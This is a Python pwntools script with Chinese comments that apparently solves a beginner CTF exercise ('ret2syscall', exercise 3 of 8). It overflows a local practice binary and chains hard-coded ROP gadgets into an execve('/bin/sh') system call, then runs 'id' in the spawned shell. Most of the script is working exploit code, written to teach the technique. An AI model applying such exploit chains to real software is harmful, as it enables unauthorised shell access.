#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 3：ret2syscall
#   题目：静态链接，没有 system，但 .data 里有 "/bin/sh"、.text 里有可用 gadget。
#   思路：直接发起 execve 系统调用 —— eax=11、ebx=&"/bin/sh"、ecx=0、edx=0，最后 int 0x80。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2syscall/ret2syscall')

OFFSET = 112
POP_ECX_EBX = 0x0806eb91              # pop ecx ; pop ebx ; ret
POP_EDX = 0x0806eb6a                  # pop edx ; ret
POP_EAX = 0x080bb196                  # pop eax ; ret
INT_80 = 0x08049421                   # int 0x80
bin_sh = next(elf.search(b'/bin/sh'))

title("3/8", "ret2syscall —— 不调用 libc，直接 int 0x80")
show_checksec(elf)
kv("gadget", "pop ecx;pop ebx=%#x  pop edx=%#x  pop eax=%#x  int 0x80=%#x"
   % (POP_ECX_EBX, POP_EDX, POP_EAX, INT_80))
kv("/bin/sh", "%#x（在 .data 段）" % bin_sh)
kv("溢出偏移", "%d 字节" % OFFSET)

step("拼系统调用：execve(\"/bin/sh\", NULL, NULL)")
note("pop ecx; pop ebx  → ecx = 0，ebx = %#x（\"/bin/sh\"）" % bin_sh)
note("pop edx            → edx = 0（envp）")
note("pop eax            → eax = 11（execve 的系统调用号）")
note("int 0x80           → 进入内核，执行 execve")

payload = b'A' * OFFSET
payload += p32(POP_ECX_EBX) + p32(0) + p32(bin_sh)
payload += p32(POP_EDX) + p32(0)
payload += p32(POP_EAX) + p32(0xb)
payload += p32(INT_80)

io = process(elf.path)
io.recvuntil(b'What do you plan to do?\n')

step("发送 payload，共 %d 字节" % len(payload))
io.sendline(payload)

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2syscall==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
